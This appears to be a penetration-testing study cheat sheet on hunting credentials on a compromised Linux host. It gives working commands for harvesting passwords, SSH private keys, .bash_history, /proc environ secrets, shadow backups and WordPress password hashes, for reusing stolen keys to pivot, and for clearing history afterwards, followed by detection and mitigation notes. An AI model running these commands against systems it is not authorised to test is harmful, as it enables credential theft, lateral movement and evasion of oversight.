

> [!TLDR]
> **WHEN:** Initial foothold is gained, and you need to find plaintext credentials, SSH keys, or connection strings to pivot or escalate.
>
> **FLOW:** ENUMERATE → SEARCH TARGETS → EXTRACT SECRETS → VALIDATE → PIVOT/ESCALATE
>
> **PRIMARY CHECKS:** `grep -r "password"` → `find -name "id_rsa"` → `cat .bash_history` → `/proc/*/environ`
>
> **GOAL:** Discover hardcoded secrets to switch users (`su`), access databases, or SSH to other machines.

---

## 🎯 OBJECTIVE

Systematically search the Linux file system, memory, and history files for stored credentials. Harvested secrets enable local privilege escalation (switching to a higher-privileged user), database extraction, or lateral movement (SSHing to other hosts).

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive automated credential hunting (if available)
linpeas.sh -a | grep -iE "password|credential|key|ssh"

# Quick custom credential search script
grep -r -iE "password|passwd|pwd|secret|key|token" /home/ /var/www/ /etc/ /opt/ 2>/dev/null
```

## Manual

### Configuration & Web Files
```bash
# Web application configs (WordPress, Drupal, custom)
find /var/www -name "wp-config.php" -o -name "config.php" -o -name ".env" 2>/dev/null

# Database configurations
find /etc -name "my.cnf" -o -name "postgresql.conf" -o -name "*.cnf" 2>/dev/null

# Application specific configs
find /opt /home -name "settings.py" -o -name "application.properties" 2>/dev/null
```

### SSH Key Discovery
```bash
# SSH private keys system-wide
find / -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null

# SSH known_hosts (for lateral movement targets)
cat /home/*/.ssh/known_hosts 2>/dev/null
cat /root/.ssh/known_hosts 2>/dev/null
```

### History, Logs & Memory
```bash
# Command history files
cat /home/*/.bash_history 2>/dev/null
cat /root/.bash_history 2>/dev/null

# Process environment variables (often contain API keys or DB passwords)
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE "pass|key|secret|token"

# System and application logs
grep -r -iE "password|auth" /var/log/ 2>/dev/null | head -20
```

### Backups & Archives
```bash
# Common backup extensions
find / -name "*.bak" -o -name "*.backup" -o -name "*.old" -o -name "*.tar.gz" 2>/dev/null

# Database dumps
find / -name "*.sql" -o -name "*.sqlite" -o -name "*.db" 2>/dev/null
```

> [!CHECK]  
> **High-Value Targets:**
> - **`wp-config.php` / `.env`:** Contains database credentials and API keys.
> - **`id_rsa` / `id_ed25519`:** SSH private keys for passwordless login.
> - **`.bash_history`:** Plaintext passwords typed in the terminal (e.g., `mysql -u root -pPassword123`).
> - **`/proc/*/environ`:** Environment variables passed to running services.

---

# 🧭 02 — DECISION TREE

```text
               CREDENTIAL HUNTING
                     │
                     ▼
          Where are secrets stored?
                     │
    ┌────────────────┼────────────────┐
    ▼                ▼                ▼
  Configs          SSH Keys         History / 
 (.env, .php,     (id_rsa,         Memory / Logs
  .cnf)          known_hosts)      (.bash_history)
    │                │                │
    ▼                ▼                ▼
 Extract DB/      Read Private     Grep for 
 App Creds        Key / Target     "password"
    │                │                │
    └────────────────┼────────────────┘
                     ▼
              Validate Credentials
                     │
            ┌────────┴────────┐
            ▼                 ▼
         Local User        Remote Host /
         (su / sudo)       Database / API
            │                 │
            └────────┬────────┘
                     ▼
               ESCALATE / PIVOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — SSH Private Key Reuse

> [!WHEN]  
> You discover an SSH private key (`id_rsa`) belonging to another user or root, and you have read access to it.

### CHECK

```bash
find / -name "id_rsa" 2>/dev/null
ls -la /home/user/.ssh/id_rsa
```

### EXPLOIT

```bash
# 1. Copy the key to your working directory
cp /home/user/.ssh/id_rsa /tmp/target_key

# 2. Fix permissions (SSH requires strict permissions)
chmod 600 /tmp/target_key

# 3. SSH into the target account (local or remote)
ssh -i /tmp/target_key user@localhost
# OR
ssh -i /tmp/target_key user@10.10.14.5
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected: Logged in as the owner of the SSH key.

---

## Attack Vector 2 — Web Application & Database Configs

> [!WHEN]  
> You find a web configuration file (e.g., `wp-config.php`, `.env`) containing database credentials.

### CHECK

```bash
cat /var/www/html/wp-config.php | grep DB_
cat /opt/app/.env | grep -iE "DB_|DATABASE|PASS"
```

### EXPLOIT

```bash
# 1. Extract credentials
# Example output: DB_USER='wp_admin', DB_PASSWORD='SuperSecret123!'

# 2. Connect to the database locally
mysql -u wp_admin -p'SuperSecret123!' -h localhost

# 3. Dump users table for password hashes
mysql> use wordpress;
mysql> SELECT user_login, user_pass FROM wp_users;
```

### NEXT

```text
Hashes extracted?
 ├── YES → Crack with hashcat/john → su / SSH as user
 └── NO  → Look for other tables with sensitive data
```

---

## Attack Vector 3 — Bash History & Process Memory

> [!WHEN]  
> A user or administrator has typed a password directly into the command line, or a service was started with credentials in environment variables.

### CHECK

```bash
# Search history for command-line passwords
cat /home/user/.bash_history | grep -iE "pass|mysql|ssh|su"

# Search process memory for environment variables
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE "pass|key|secret"
```

### EXPLOIT

```bash
# 1. Extract the password from history/memory
# Example from history: mysql -u root -p'RootPassword123'
# Example from environ: DB_PASSWORD=AdminPass456

# 2. Switch user or access service
su - admin_user
# OR
mysql -u root -p'RootPassword123'
```

---

## Attack Vector 4 — Backup & Archive Extraction

> [!WHEN]  
> You find old configuration backups (`.bak`, `.tar.gz`, `.sql`) that may contain previous passwords or database dumps.

### CHECK

```bash
find / -name "*.bak" -o -name "*.sql.gz" 2>/dev/null
ls -la /var/backups/
```

### EXPLOIT

```bash
# 1. Extract or read the backup file
cat /etc/shadow.bak
tar -xzf /var/backups/home.tar.gz -C /tmp/

# 2. Analyze extracted files for credentials
grep -r "password" /tmp/home/
cat /tmp/home/.ssh/id_rsa
```

---

# 🧪 04 — VERIFICATION

After harvesting credentials:

```bash
# Test local user switching
su - target_user

# Test SSH lateral movement
ssh -i id_rsa target_user@target_ip

# Test database access
mysql -u user -p'password' -e "SELECT current_user();"
```

> [!SUCCESS]  
> Confirm that the harvested credentials grant access to a new, more privileged context or a new host.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove copied private keys and clear your own history to avoid leaving plaintext credentials on disk.

### Remove Extracted Keys

```bash
rm -f /tmp/target_key
rm -f /tmp/extracted_backup.sql
```

### Clear Your Own History

```bash
# If you typed a password in the terminal during testing
history -d $(history | grep "password" | awk '{print $1}')
history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
CREDENTIAL HUNTING
│
├── SSH Keys found (id_rsa)?
│      └── YES → chmod 600 → ssh -i key user@host
│
├── Web Configs found (.env, wp-config)?
│      └── YES → Extract DB creds → Dump DB → Crack hashes
│
├── History / Memory (environ) contains passwords?
│      └── YES → su - user / mysql -u root -p
│
└── Backups (.bak, .tar.gz) found?
       └── YES → Extract → Read old configs / shadow files
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Find SSH private keys|`find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null`|
|Find web configs|`find /var/www /opt -name "wp-config.php" -o -name ".env" 2>/dev/null`|
|Search for passwords|`grep -r -iE "password\|secret\|key" /etc/ /home/ /var/www/ 2>/dev/null`|
|Check process memory|`cat /proc/*/environ 2>/dev/null \| tr '\0' '\n' \| grep -i pass`|
|Read bash history|`cat /home/*/.bash_history 2>/dev/null`|
|Find backup files|`find / -name "*.bak" -o -name "*.sql" -o -name "*.tar.gz" 2>/dev/null`|
|Fix SSH key perms|`chmod 600 id_rsa`|
|Use SSH key|`ssh -i id_rsa user@host`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|SSH Key Theft|Unexpected SSH logins, FIM alerts on `.ssh` directories|Enforce passphrase on SSH keys; restrict `.ssh` permissions (`700`/`600`)|
|Hardcoded Configs|Code scanning tools (SAST) detecting secrets|Use environment variables or secret Managers (Vault, AWS Secrets Manager)|
|History Leakage|Audit logs showing `cat .bash_history`|Disable history for sensitive commands; clear history after admin tasks|
|Memory Scraping|Auditd rules monitoring `/proc/*/environ` access|Avoid passing passwords as CLI arguments; use prompt or secure env injection|
|Backup Exposure|FIM alerts on `/var/backups` or `.bak` file creation|Encrypt backups; restrict backup directory permissions; delete old backups|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the file exists."**
> 
> The vulnerability is **the storage of plaintext secrets in locations accessible to lower-privileged users, or the failure to clear operational artifacts (history, memory, backups).**

> [!TLDR]  
> **1. Search configs/history/memory → 2. Extract plaintext secrets or keys → 3. Fix permissions (if SSH) → 4. Validate credentials (su/ssh/mysql) → 5. Pivot/Escalate → 6. Clean up your own traces.**

> [!WARNING]  
> **Always check file permissions before using an SSH key.** If you copy an `id_rsa` file to `/tmp`, SSH will reject it with "Permissions 0644 are too open". You **must** run `chmod 600 id_rsa` before using it.